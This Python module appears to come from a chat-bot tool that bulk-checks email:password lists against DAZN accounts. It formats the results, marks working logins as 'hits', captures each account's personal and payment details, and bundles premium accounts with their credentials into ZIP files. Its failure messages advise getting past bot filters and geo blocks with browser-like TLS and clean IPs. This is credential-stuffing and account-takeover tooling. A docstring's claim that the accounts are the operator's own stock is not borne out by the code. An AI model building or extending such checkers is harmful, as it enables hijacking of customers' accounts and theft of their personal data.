        "last_payment_amount", "last_payment_status", "ppv_count",
        "ppv_purchases")),
    ("Account", "user", "👤", (
        "name", "first_name", "last_name", "username",
        "email_masked", "email_verified", "phone",
        "phone_verified", "dob_year", "age", "age_verified",
        "gender", "country", "home_location", "address_area",
        "language", "timezone", "created", "last_login",
        "account_status", "suspended", "two_factor",
        "login_provider", "parental_pin", "marketing_emails",
        "favourite_teams", "favourite_sports", "account_id")),
    ("Devices & profiles", "tv", "📺", (
        "profiles_count", "profiles", "devices", "devices_count",
        "devices_list")),
    ("Check", "key", "🔑", ("live_check", "checked_at")),
]


def format_dazn_card(cap, footer=None):
    cap = cap or {}
    labels = {key: label for label, key in CAPTURE_ROWS}
    sections = []
    for header, slot, fallback, keys in _CARD_GROUPS:
        rows_out = [(labels[k], _row_value(cap, k))

                    for k in keys if k in labels

                    and _row_value(cap, k) is not None]

        if rows_out:

            sections.append({
            "header": header, "slot": slot,
            "fallback": fallback, "rows": rows_out})
    title = "DAZN capture"
    if cap.get("plan"):
        title += " — %s" % cap["plan"]
    return uiformat.capture_card(title, sections, footer=footer,
                                 title_slot="success",
                                 title_fallback="⚽")


def format_dazn_failure(verdict, detail):
    msgs = {
        "wrong_password": "DAZN rejected the email/password.",
        "bot_blocked": ("DAZN's bot filter blocked the login "
                        "request even with Chrome TLS — the "
                        "password was NOT tested. This needs a "
                        "clean egress/IP, not a new password."),
        "rate_limited": "DAZN rate-limited the login — wait and retry once.",
        "captcha": "DAZN asked for a captcha — requests login cannot pass it.",
        "geo_blocked": "DAZN geo/territory restriction from this IP — needs an egress in a DAZN country, not a new password.",
        "network_timeout": "DAZN sign-in timed out (network) — the password was NOT tested. Retry once; if it repeats, clean egress is needed.",
        "network": "Network error reaching DAZN — the password was NOT tested.",
        "login_rejected": "DAZN rejected the login — not proven to be a wrong password.",
        "forbidden": "DAZN returned HTTP 403 (not the known bot-filter shape).",
        "tv_not_proven": "DAZN TV activation needs the 6-digit PIN from the TV.",
        "tv_device_link": "DAZN TV QR approval did not complete — see below.",
        "invalid_code": "DAZN did not recognise that TV code (wrong or expired).",
        "session_expired": "DAZN session expired — check the account again with /dazn.",
        "no_accounts": "No DAZN account loaded — send /dazn and check an account first.",
    }
    bullets = [msgs.get(verdict, "DAZN check failed.")]
    if detail and detail not in bullets[0]:
        bullets.append(detail)
    return uiformat.capture_card(
        "DAZN check failed",
        [{"header": "What happened", "slot": "error",
          "fallback": "❌", "bullets": bullets}],
        title_slot="error", title_fallback="⚽")


def _counts(results):
    alive = [r for r in results if r.get("alive")]
    premium = sum(1 for r in alive
                  if (r.get("capture") or {}).get("is_premium"))
    base = sc.counts(results)
    base.update({"alive": len(alive),
            "failed": len(results) - len(alive)})
    return base


def format_dazn_progress(done, total, hits=0, premium=0, free=0,
                         failed=0, stage="checking", skipped=0,
                         elapsed_s=None, last_hits=None,
                         bad=None, errors=None,
                                  on_hold=0, expired=0):
    if bad is None:
        bad = failed - (errors or 0)
    if errors is None:
        errors = max(0, failed - bad)
    return uiformat.progress_card(
        "DAZN", done, total, hits=premium, bad=bad, free=free,
        errors=errors, elapsed_s=elapsed_s, last_hits=last_hits,
        on_hold=on_hold, expired=expired)

def format_dazn_summary(results, total, meta=None,
                        stopped=None):
    """Final bulk summary card (HTML)."""
    meta = meta or {}
    c = _counts(results)
    bullets = [
        "Checked: %d/%d" % (len(results), total),
        "✅ Hits: %d  (👑 Premium active)" % c["hit"],
        "🆓 Free: %d" % c["free"],
        "⏸ On-Hold: %d" % c["on_hold"],
        "⌛ Expired: %d" % c["expired"],
        "❌ Bad: %d" % c["bad"],
        "🔵 Retrying: %d" % c["retrying"],
    ]
    if meta.get("skipped"):
        bullets.append("Skipped lines: %d" % meta["skipped"])
    if meta.get("duplicates"):
        bullets.append("Duplicates removed: %d"
                       % meta["duplicates"])
    if meta.get("capped"):
        bullets.append("Over the %d cap, not checked: %d"
                       % (meta.get("cap") or BULK_CAP,
                          meta["capped"]))
    if stopped:
        bullets.append(
            "⏸ Stopped early (%s) — %d account(s) not checked. "
            "Partial results below; wait before retrying the "
            "rest." % (stopped, max(0, total - len(results))))
    if c["alive"]:
        bullets.append("Alive accounts saved for /dazntv "
                       "(strongest first, 12h).")
    bullets.append("PREMIUM ONLY accepted: results/ZIP contain "
                   "premium accounts only (mail:pass premium "
                   "only); Free/On-Hold/Expired in separate "
                   "files, never mixed into hits.")
    return uiformat.capture_card(
        "DAZN bulk check done",
        [{"header": "Summary", "slot": "success",
          "fallback": "⚽", "bullets": bullets}],
        title_slot="success", title_fallback="⚽")


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    """Plain-text results: one block per account, full capture.

    Every HIT block includes its mail:pass exactly as supplied
    (Mohamad's own checked stock, delivered back in his bot
    file). Tokens are never written; fails carry no password.
    """
    meta = meta or {}
    c = _counts(results)
    lines = ["DAZN check results",
             "Source: %s" % (source_name or "bot input"),
             "Checked: %d/%d  %s"
             % (len(results),
                total if total is not None else len(results),
                sc.classify.summary_line(results))]
    if meta.get("skipped") or meta.get("duplicates") \
            or meta.get("capped"):
        lines.append("Skipped lines: %d  Duplicates: %d  "
                     "Over cap: %d" % (meta.get("skipped", 0),
                                        meta.get("duplicates", 0),
                                        meta.get("capped", 0)))
    if stopped:
        lines.append("Stopped early: %s (partial results)"
                     % stopped)
    lines.append("PREMIUM ACTIVE hits below only; Free / "
                 "On-Hold / Expired in separate files.")
    lines.append("")
    premium_results = sc.premium_results(results)
    # Horizontal: ONE pipe line per premium account.
    for r in premium_results:
        lines.append(sc.pipe_line(
            r.get("capture") or {}, CAPTURE_ROWS,
            mailpass=r.get("mailpass")
            if r.get("alive") else None))
    return "\n".join(lines) + "\n"


def render_free_file(results, source_name=""):
    """FREE file: free/expired-alive only, pipe lines."""
    return sc.render_free_results(
        "DAZN", CAPTURE_ROWS, (), results, source_name)


def build_hits_zip(results, source_name=""):
    """ZIP bytes: hits.txt + captures/<n>.txt (alive only).

    Every hit includes mail:pass (see render_results_file);
    tokens never included. Returns None when no hits.
    """
    alive = sc.premium_results(results)
    if not alive and not (sc.free_results(results)
                          or sc.on_hold_results(results)
                          or sc.expired_results(results)
                            or sc.problem_results(results)):
        return None
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        if alive:
            zf.writestr("hits.txt", render_results_file(
                results, source_name))
        for i, r in enumerate(alive, 1):
            cap = r.get("capture") or {}
            kind = "premium" if cap.get("is_premium") else "free"
            zf.writestr("captures/%03d_%s.txt" % (i, kind),
                        sc.pipe_line(cap, CAPTURE_ROWS, mailpass=r.get("mailpass"))
                        + "\n")
        sc._write_all_category_folders(zf, "DAZN", CAPTURE_ROWS, (),
                              results, source_name)
    return buf.getvalue()



def build_premium_zip(results, source_name=""):
    """Premium-only ZIP: premium.txt + captures (mail:pass)."""
    premium = sc.premium_results(results)
    if not premium and not (sc.free_results(results)
                            or sc.on_hold_results(results)
                            or sc.expired_results(results)
                            or sc.problem_results(results)):
        return None
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        if premium:
            zf.writestr("premium.txt", render_results_file(
                results, source_name))
        for i, r in enumerate(premium, 1):
            zf.writestr("captures/%03d_premium.txt" % i,
                        sc.pipe_line(r.get("capture") or {}, CAPTURE_ROWS, mailpass=r.get("mailpass"))
                        + "\n")
        sc._write_all_category_folders(zf, "DAZN", CAPTURE_ROWS, (),
                              results, source_name)
    return buf.getvalue()
